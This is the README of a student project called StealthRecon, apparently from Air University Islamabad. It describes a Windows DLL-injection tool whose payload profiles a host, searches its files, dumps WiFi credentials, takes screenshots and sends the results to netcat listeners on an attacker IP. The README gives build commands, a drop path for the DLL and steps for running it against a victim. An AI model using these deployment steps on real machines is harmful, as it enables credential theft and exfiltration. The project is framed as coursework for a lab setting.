# StealthRecon
Windows API (WinAPI) C++ project exploring system internals, process enumeration, and memory-level operations for cybersecurity learning and research.
<!--
StealthRecon — Repository README
-->

<div align="center">

```
███████╗████████╗███████╗ █████╗ ██╗  ████████╗██╗  ██╗
██╔════╝╚══██╔══╝██╔════╝██╔══██╗██║  ╚══██╔══╝██║  ██║
███████╗   ██║   █████╗  ███████║██║     ██║   ███████║
╚════██║   ██║   ██╔══╝  ██╔══██║██║     ██║   ██╔══██║
███████║   ██║   ███████╗██║  ██║███████╗██║   ██║  ██║
╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝╚══════╝╚═╝   ╚═╝  ╚═╝
          R  E  C  O  N     F  R  A  M  E  W  O  R  K
```

![Language](https://img.shields.io/badge/Language-C%2B%2B17-00599C?style=flat-square&logo=cplusplus)
![Platform](https://img.shields.io/badge/Platform-Windows_10%2F11_x64-0078D4?style=flat-square&logo=windows)
![University](https://img.shields.io/badge/Uni-Air_University_Islamabad-FF6B6B?style=flat-square)
![License](https://img.shields.io/badge/License-Educational_Only-yellow?style=flat-square)
![Status](https://img.shields.io/badge/Status-All_13_Tests_Passed-4CAF50?style=flat-square)

> **An OOP-based post-exploitation reconnaissance framework built for academic demonstration.**  
> Conceptually inspired by Cobalt Strike / Metasploit — scoped strictly to a controlled lab VM.

</div>

---

## Architecture

```
┌─────────────────────────────────────────────────────────────────────┐
│                    TWO-BINARY DESIGN                                │
│                                                                     │
│   StealthRecon.exe          ──── injects ────►    ReconDLL.dll      │
│   (Injector / Attacker side)                   (Payload / In-memory)│
│                                                                     │
│   ┌─────────────────┐              ┌──────────────────────────────┐ │
│   │  ProcessFinder  │              │     ReconOrchestrator        │ │
│   │  ClassicInjector│              │  ┌───────────────────────┐   │ │
│   │  «IInjector»    │              │  │  SystemProfiler       │   │ │
│   │  main.cpp       │              │  │  FileHunter           │   │ │
│   └────────┬────────┘              │  │  Wifi (CredDumper)    │   │ │
│            │ VirtualAllocEx        │  │  ScreenshotCapture    │   │ │
│            │ WriteProcessMemory    │  │  Exfile ×2 (TCP)      │   │ │
│            │ CreateRemoteThread    │  └───────────────────────┘   │ │
│            └──────────────────────►  DllMain → worker thread      │ │
│                                   └──────────────────────────────┘ │
└─────────────────────────────────────────────────────────────────────┘

Exfiltration:  report.txt ──► nc -lvnp 4444
               screenshot  ──► nc -lvnp 4445
```

---

## OOP Concepts Demonstrated

| Pillar | Implementation |
|--------|---------------|
| **Encapsulation** | `ClassicInjector` hides all WinAPI handles behind `inject(pid, dllPath)` · `Exfile` wraps Winsock2 behind `sendFile()` |
| **Abstraction** | `IInjector` pure-virtual ABC decouples injection strategy from `main()` |
| **Inheritance** | `ClassicInjector : public IInjector` — IS-A relationship, open for `ReflectiveInjector` extension |
| **Polymorphism** | `IInjector* injector = new ClassicInjector()` — runtime dispatch via virtual method |
| **Composition** | `ReconOrchestrator` owns all module instances as member objects (HAS-A) |
| **SRP** | Every class has exactly one reason to change — see class table below |

---

## Class Responsibilities

```
┌──────────────────────┬──────────────────────────────────────────────┐
│  Class               │  Single Responsibility                       │
├──────────────────────┼──────────────────────────────────────────────┤
│  ProcessFinder       │  Find a running process PID by name          │
│  IInjector           │  Abstract injection interface                │
│  ClassicInjector     │  Classic LoadLibraryA DLL injection          │
│  SystemProfiler      │  CPU · RAM · Defender status via WinAPI      │
│  FileHunter          │  Recursive file search under target dir      │
│  Wifi                │  WiFi credential dump via netsh              │
│  ScreenshotCapture   │  Full-screen BMP capture via GDI+            │
│  ReconOrchestrator   │  Pipeline coordinator · report writer        │
│  Exfile              │  TCP file transmission via Winsock2          │
└──────────────────────┴──────────────────────────────────────────────┘
```

---

## Repository Structure

```
StealthRecon/
├── src/
│   ├── Injector/
│   │   └── main.cpp              ← ProcessFinder + ClassicInjector + IInjector
│   └── Payload/
│       └── project.cpp           ← ReconOrchestrator + all recon modules + DllMain
├── docs/
│   ├── StealthRecon_Report.pdf   ← Full academic report (22 pages)
│   ├── ARCHITECTURE.md
│   ├── BUILD_GUIDE.md
│   └── MITRE_MAPPING.md
├── .gitignore
├── LICENSE
└── README.md
```

---

## Build & Run

> ⚠️ **Lab use only.** Requires Windows Defender disabled, Administrator privileges, controlled VM.

**Compile Injector:**
```bash
x86_64-w64-mingw32-g++ -o StealthRecon.exe src/Injector/main.cpp \
  -lkernel32 -std=c++17
```

**Compile Payload DLL** (set your attacker IP first):
```bash
# Edit ReconOrchestrator constructor IP before compiling:
#   ReconOrchestrator() : r1("YOUR_IP", 4444), r2("YOUR_IP", 4445) {}

x86_64-w64-mingw32-g++ -shared -o project.dll src/Payload/project.cpp \
  -lws2_32 -lgdi32 -ladvapi32 -lgdiplus -std=c++17
```

**Setup & Execute:**
```bash
# 1. Place project.dll on victim:  C:\Users\Public\project.dll
# 2. Start listeners on attacker:
nc -lvnp 4444 > report.txt
nc -lvnp 4445 > screenshot.bmp

# 3. Run injector as Administrator on victim:
.\StealthRecon.exe --target notepad.exe
```

---

## MITRE ATT&CK Mapping

| Technique ID | Name | Module |
|-------------|------|--------|
| T1055.001 | Dynamic-link Library Injection | `ClassicInjector` |
| T1082 | System Information Discovery | `SystemProfiler` |
| T1083 | File and Directory Discovery | `FileHunter` |
| T1016 | System Network Configuration Discovery | `Wifi` |
| T1113 | Screen Capture | `ScreenshotCapture` |
| T1041 | Exfiltration Over C2 Channel | `Exfile` |

---

## Test Results

All 13 test cases passed in controlled lab environment.

```
TC-01  ✅  CLI arg validation
TC-02  ✅  Process discovery (notepad.exe found)
TC-03  ✅  Process not found — graceful exit
TC-04  ✅  DLL injection successful
TC-05  ✅  System profile in report (CPU · RAM · arch)
TC-06  ✅  Defender status detected
TC-07  ✅  File hunt — flag.txt located
TC-08  ✅  WiFi credentials dumped
TC-09  ✅  Screenshot saved as BMP
TC-10  ✅  Full report.txt generated
TC-11  ✅  report.txt received via Netcat (port 4444)
TC-12  ✅  screenshot.bmp received via Netcat (port 4445)
TC-13  ✅  Zero unclosed handles (handle-leak test)
```

---

## Team

| Member | Roll No. | Modules |
|--------|----------|---------|
| **Abdul Haseeb** | 2500710 | `ProcessFinder` · `ClassicInjector` · `IInjector` · `main.cpp` · CLI |
| **Muhammad Faizan Adil** | 2500648 | `ReconOrchestrator` · `SystemProfiler` · `FileHunter` · `ScreenshotCapture` |
| **Akash Zahra** | 2500628 | `Wifi` (CredentialDumper) · `Exfile` (TCP) · Report gen · Test cases · Risk analysis |

---

## SDK Dependencies

```
Kernel32    →  Process enumeration, memory ops, threading
AdvAPI32    →  Service Control Manager (Defender check)
Winsock2    →  TCP exfiltration (ws2_32.lib)
GDI32       →  Screen capture (BitBlt, compatible DC)
GDI+        →  BMP encoding (gdiplus.lib)
WLAN API    →  WiFi profile enumeration
```

---

<div align="center">

*For educational and academic use only — authorized lab environment*

</div>
